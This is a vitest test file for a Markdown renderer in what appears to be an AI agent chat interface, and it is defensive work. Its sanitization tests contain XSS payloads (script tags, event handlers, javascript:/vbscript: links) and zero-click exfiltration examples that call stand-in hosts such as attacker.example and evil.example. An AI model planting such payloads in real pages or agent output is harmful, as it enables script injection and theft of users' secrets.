import { describe, expect, it } from "vitest";
import { answerBlocks, renderMarkdown } from "../markdown.js";

function parseHtml(html: string): DocumentFragment {
  const template = document.createElement("template");
  template.innerHTML = html;
  return template.content;
}

describe("assistant visualization markers", () => {
  const path = "zavod-viz:" + "b".repeat(64);
  const marker = "![Chart](" + path + ")";
  const native = '\ue200visualize\ue202{"path":"/home/example/.codex/visualizations/T_1/name-2.html","mode":"wide"}\ue201';

  it("accepts a complete paragraph, counting title length in Unicode code points", () => {
    const title = "📈".repeat(120);
    expect(answerBlocks(marker.replace("Chart", title))).toMatchObject([
      { kind: "visualization", path, title, wide: false, closed: false },
    ]);
    expect(answerBlocks(native)).toMatchObject([
      { kind: "visualization", path: "zavod-viz:codex/T_1/name-2.html", wide: true, closed: false },
    ]);
  });

  it("marks visualization paragraphs closed only once a real blank line follows", () => {
    for (const openSource of [
      marker,
      marker + " ",
      marker + "\n",
      marker + "\n   ",
      marker + "\n#",
      marker + "\n```",
      marker + "\n***",
      marker + "\n- First",
      marker + "\n- First ",
      marker + "\n- First  ",
      marker + "\n-\tFirst\n",
      marker + "\n1. First ",
      marker + "\n| A | B |\n| --- | --- |",
      marker + "\nA\n:---\n",
      "- prev \n\n" + marker + "\n- First ",
    ]) {
      const blocks = answerBlocks(openSource);
      const viz = blocks.find((b) => b.kind === "visualization");
      expect(viz, openSource).toMatchObject({ kind: "visualization", closed: false });
    }

    for (const closedSource of [
      marker + "\n\n",
      marker + " \n\n",
      marker + "\r\n\r\n",
      marker + "\n   \n",
      marker + "\n\t\n",
      marker + "\n\nAfter",
      marker + "\n# Heading\n\n",
      marker + "\n- First\n\n",
      marker + "\n-\tFirst\n\n-",
      marker + "\n| A | B |\n| --- | --- |\n\n",
      marker + "\nA\n:---\n\n-",
      marker + "\n\n| A | B |\n| --- | --- |",
      "- prev \n\n" + marker + "\n- First\n\n",
    ]) {
      const blocks = answerBlocks(closedSource);
      const viz = blocks.find((b) => b.kind === "visualization");
      expect(viz, closedSource).toMatchObject({ kind: "visualization", closed: true });
    }
  });

  it("keeps closed monotonic character-by-character while streaming lists, tables, and headings", () => {
    for (const full of [
      "Intro\n\n" + marker + "\n\nOutro paragraph.",
      marker + "\n- First item with  multiple   spaces\n- Second item\n\nNext",
      marker + "\n-\tFirst\n-\tSecond\n\n-",
      marker + "\n1. Ordered   item\n2. Next\n\n",
      marker + "\n| A | B |\n| --- | --- |\n| 1 | 2 |\n\n-",
      marker + "\n| A | B |\n| --- | --- |x",
      marker + "\nA\n:---\n-\n\n-",
      marker + "\n#not-a-heading\n\n-",
      marker + "\n***not-hr\n\n-",
      marker + "\n```a`b\n\n-",
    ]) {
      let everClosed = false;
      for (let len = 1; len <= full.length; len++) {
        const viz = answerBlocks(full.slice(0, len)).find((b) => b.kind === "visualization");
        if (everClosed) {
          expect(viz, full.slice(0, len)).toMatchObject({ kind: "visualization", closed: true });
        } else if (viz?.closed) {
          everClosed = true;
        }
      }
    }
  });

  it("leaves examples, invalid identifiers and unfinished markers in Markdown", () => {
    for (const source of [
      "> " + marker, "- " + marker, "    " + marker, "`" + marker + "`",
      "Before\n" + marker, marker + "\nAfter", "~~~\n" + native + "\n~~~",
      marker.slice(0, -1), marker.replace(path, path + "?other"),
      marker.replace(path, path.toUpperCase()), marker.replace(path, path.slice(0, -1)),
      ...["", " ", "bad\\title", "bad[title]", "bad\u0080title", "📈".repeat(121)]
        .map((title) => marker.replace("Chart", title)),
      native.slice(0, -1), native.replace("T_1", ".."), native.replace(".codex/", ""),
      native.replace("name-2", "x".repeat(129)), native.replace("name-2", "path/file"),
      native.replace(".html", ".txt"), native.replace("path", "file"),
    ]) {
      const blocks = answerBlocks(source);
      expect(blocks, source).toHaveLength(1);
      const [block] = blocks;
      expect(block.kind, source).toBe("markdown");
      if (block.kind === "markdown") {
        expect(renderMarkdown(block.content), source).toEqual(renderMarkdown(source));
      }
    }
  });
});

describe("renderMarkdown", () => {
  it("returns empty string for empty input", () => {
    expect(renderMarkdown("")).toBe("");
  });

  it("renders GFM formatting: headings, bold, italic, inline code, fenced code blocks, lists, blockquotes, and tables", () => {
    const md = [
      "## Summary",
      "",
      "This has **bold**, *italic*, ~~strike~~, and `const x = 1` inline code.",
      "",
      "```ts",
      "export function add(a: number, b: number): number {",
      "  return a + b;",
      "}",
      "```",
      "",
      "- First item",
      "- Second item",
      "",
      "> Quoted note",
      "",
      "| Col A | Col B |",
      "| --- | --- |",
      "| 1 | 2 |",
    ].join("\n");

    const html = renderMarkdown(md);
    const frag = parseHtml(html);

    expect(frag.querySelector("h2")?.textContent).toBe("Summary");
    expect(frag.querySelector("strong")?.textContent).toBe("bold");
    expect(frag.querySelector("em")?.textContent).toBe("italic");
    expect(frag.querySelector("del")?.textContent).toBe("strike");

    const inlineCode = frag.querySelector("p code");
    expect(inlineCode?.textContent).toBe("const x = 1");

    const fencedCode = frag.querySelector("pre > code");
    expect(fencedCode?.textContent).toContain("export function add");

    const listItems = Array.from(frag.querySelectorAll("ul > li")).map((li) =>
      li.textContent?.trim(),
    );
    expect(listItems).toEqual(["First item", "Second item"]);

    expect(frag.querySelector("blockquote p")?.textContent).toBe("Quoted note");
    expect(frag.querySelectorAll("table th")).toHaveLength(2);
    expect(frag.querySelectorAll("table td")).toHaveLength(2);
  });

  it("renders http and https links with target=_blank and rel=noopener noreferrer", () => {
    const html = renderMarkdown(
      "Visit [Docs](https://example.com/docs) and [Local](http://localhost:8080/status).",
    );
    const frag = parseHtml(html);
    const links = Array.from(frag.querySelectorAll("a"));

    expect(links).toHaveLength(2);
    expect(links[0].getAttribute("href")).toBe("https://example.com/docs");
    expect(links[0].getAttribute("target")).toBe("_blank");
    expect(links[0].getAttribute("rel")).toBe("noopener noreferrer");

    expect(links[1].getAttribute("href")).toBe("http://localhost:8080/status");
    expect(links[1].getAttribute("target")).toBe("_blank");
    expect(links[1].getAttribute("rel")).toBe("noopener noreferrer");
  });

  it("retains local file and sandbox links and image labels without exposing local URI schemes", () => {
    const html = renderMarkdown([
      "**[Demo](sandbox:/tmp/session/demo.html)** · [Source](file:///work/src/a%20b.ts#L42)",
      "![Preview](sandbox:/tmp/session/preview.png)",
      "![Sample](file:///work/sample.png)",
    ].join("\n\n"));
    const frag = parseHtml(html);
    const links = Array.from(frag.querySelectorAll("a"));
    expect(links.map((a) => [a.textContent, a.getAttribute("data-zavod-file-href")])).toEqual([
      ["Demo", "/tmp/session/demo.html"],
      ["Source", "/work/src/a%20b.ts#L42"],
      ["Preview", "/tmp/session/preview.png"],
      ["Sample", "/work/sample.png"],
    ]);
    expect(html).not.toMatch(/sandbox:|file:\/\//i);
    expect(frag.querySelector("img")).toBeNull();
  });

  it("renders remote Markdown images as external links and strips raw HTML media tags to prevent zero-click exfiltration", () => {
    const html = renderMarkdown([
      "![Leak](https://attacker.example/pixel?secret=123)",
      "[![Badge](https://attacker.example/badge.svg)](https://docs.example/page)",
      '<img src="https://attacker.example/raw.png" alt="raw">',
      '<video poster="https://attacker.example/poster.jpg" src="https://attacker.example/v.mp4"></video>',
      '<audio src="https://attacker.example/a.mp3"></audio>',
      '<picture><source srcset="https://attacker.example/p.webp"><img src="https://attacker.example/p.png"></picture>',
    ].join("\n\n"));
    const frag = parseHtml(html);

    expect(frag.querySelector("img, video, audio, picture, source, track")).toBeNull();
    const links = Array.from(frag.querySelectorAll("a"));
    expect(links).toHaveLength(2);
    expect(links[0].getAttribute("href")).toBe("https://attacker.example/pixel?secret=123");
    expect(links[0].textContent).toBe("Leak");
    expect(links[0].getAttribute("target")).toBe("_blank");
    expect(links[0].getAttribute("rel")).toBe("noopener noreferrer");

    expect(links[1].getAttribute("href")).toBe("https://docs.example/page");
    expect(links[1].textContent).toBe("Badge");
  });

  it("keeps the enclosing destination when a local image labels a link", () => {
    const frag = parseHtml(renderMarkdown([
      "[![Preview](sandbox:/tmp/session/image.png)](https://example.com)",
      "[**![Demo & <span>](file:///work/image.png)**](sandbox:/tmp/session/demo.html)",
    ].join("\n\n")));
    const links = frag.querySelectorAll("a");
    expect(links).toHaveLength(2);
    expect(links[0].textContent).toBe("Preview");
    expect(links[0].getAttribute("href")).toBe("https://example.com");
    expect(links[1].querySelector("strong")?.textContent).toBe("Demo & <span>");
    expect(links[1].getAttribute("data-zavod-file-href")).toBe("/tmp/session/demo.html");
    expect(frag.querySelector("img, span")).toBeNull();
  });

  it("rejects remote authorities and unsafe paths in agent file links", () => {
    const html = renderMarkdown([
      "[Remote](file://host/a.txt)",
      "[Remote](sandbox://host/a.txt)",
      "[Traversal](file:///work/%2e%2e/a.txt)",
      "[Traversal](sandbox:/work/%252e%252e/a.txt)",
      "[Network](sandbox:/%2fhost/a.txt)",
    ].join("\n"));
    expect(parseHtml(html).querySelector("a")).toBeNull();
  });

  it("enforces safe external link attributes on raw HTML anchor tags too", () => {
    const html = renderMarkdown(
      '<a href="https://example.com/raw" onclick="alert(1)">Raw link</a>',
    );
    const frag = parseHtml(html);
    const link = frag.querySelector("a");

    expect(link).not.toBeNull();
    expect(link?.getAttribute("href")).toBe("https://example.com/raw");
    expect(link?.getAttribute("target")).toBe("_blank");
    expect(link?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(link?.hasAttribute("onclick")).toBe(false);
  });

  it("strips script tags, event handlers, javascript: links, iframes, and inline styles", () => {
    const malicious = [
      '<script>window.__pwned = true; alert("xss")</script>',
      '<img src="x" onerror="alert(1)" alt="pic">',
      "[Click me](javascript:alert(1))",
      '<a href="javascript:alert(2)" target="_blank">Bad Raw Link</a>',
      '<a href="data:text/html,<script>alert(3)</script>">Data Link</a>',
      '<iframe src="https://evil.example"></iframe>',
      "<style>body { display: none; }</style>",
      '<div style="color: red" onmouseover="alert(4)">Safe text</div>',
    ].join("\n\n");

    const html = renderMarkdown(malicious);
    const frag = parseHtml(html);

    expect(frag.querySelector("script")).toBeNull();
    expect(frag.querySelector("iframe")).toBeNull();
    expect(frag.querySelector("style")).toBeNull();

    const img = frag.querySelector("img");
    if (img) {
      expect(img.hasAttribute("onerror")).toBe(false);
    }

    for (const anchor of Array.from(frag.querySelectorAll("a"))) {
      const href = anchor.getAttribute("href") ?? "";
      expect(href.toLowerCase()).not.toContain("javascript:");
      expect(href.toLowerCase()).not.toContain("data:");
      if (!href) {
        expect(anchor.hasAttribute("target")).toBe(false);
      }
    }

    expect(html.toLowerCase()).not.toContain("onerror=");
    expect(html.toLowerCase()).not.toContain("onmouseover=");
    expect(html.toLowerCase()).not.toContain("javascript:");
    expect(html.toLowerCase()).not.toContain("style=");
    expect(html).not.toContain("<script");
    expect(frag.querySelector("div")?.hasAttribute("style")).toBe(false);
    expect(frag.textContent).toContain("Safe text");
  });

  it("neutralizes protocol-relative URLs and vbscript: links in both markdown and raw HTML", () => {
    const input = [
      "[phish](//evil.com/path)",
      "[phish-backslash](/\\evil.com/path)",
      "[vb](vbscript:msgbox(1))",
      '<a href="//evil.com/path" target="_blank">raw</a>',
      '<a href="/\\evil.com/path" target="_blank">raw-backslash</a>',
      '<a href="vbscript:msgbox(1)" target="_blank">raw-vb</a>',
    ].join("\n\n");

    const html = renderMarkdown(input);
    const frag = parseHtml(html);

    for (const anchor of Array.from(frag.querySelectorAll("a"))) {
      expect(anchor.hasAttribute("href")).toBe(false);
      expect(anchor.hasAttribute("target")).toBe(false);
      expect(anchor.hasAttribute("rel")).toBe(false);
    }

    expect(html.toLowerCase()).not.toContain("evil.com");
    expect(html.toLowerCase()).not.toContain("vbscript:");
    expect(frag.textContent).toContain("phish");
    expect(frag.textContent).toContain("raw");
  });

  it("strips zero-click HTML resource attributes while preserving GFM task checkboxes", () => {
    const input = [
      '<input type="image" src="https://evil.example/leak.png" alt="btn">',
      '<table background="https://evil.example/tbl.png"><tr><td background="/api/auth/redeem?token=abc">cell</td></tr></table>',
      '<button formaction="https://evil.example/steal">go</button>',
      "- [x] Done item",
      "- [ ] Todo item",
    ].join("\n\n");

    const html = renderMarkdown(input);
    const frag = parseHtml(html);

    expect(html.toLowerCase()).not.toContain("evil.example");
    expect(html.toLowerCase()).not.toContain("/api/auth/redeem");
    expect(frag.querySelector("[src], [srcset], [background], [poster], [action], [formaction]")).toBeNull();

    const checkboxes = frag.querySelectorAll('input[type="checkbox"]');
    expect(checkboxes).toHaveLength(2);
    expect((checkboxes[0] as HTMLInputElement).checked).toBe(true);
    expect((checkboxes[1] as HTMLInputElement).checked).toBe(false);
  });

  it("preserves safe relative, hash anchor, and mailto links without target=_blank", () => {
    const input = [
      "[Guide](/docs/guide)",
      "[Section](#section-1)",
      "[Email](mailto:test@example.com)",
      '<a href="/docs/raw" target="_blank" rel="opener">Raw Guide</a>',
    ].join("\n\n");

    const html = renderMarkdown(input);
    const frag = parseHtml(html);
    const links = Array.from(frag.querySelectorAll("a"));

    expect(links).toHaveLength(4);
    expect(links.map((a) => a.getAttribute("href"))).toEqual([
      "/docs/guide",
      "#section-1",
      "mailto:test@example.com",
      "/docs/raw",
    ]);

    for (const anchor of links) {
      expect(anchor.hasAttribute("target")).toBe(false);
      expect(anchor.hasAttribute("rel")).toBe(false);
    }
  });
});
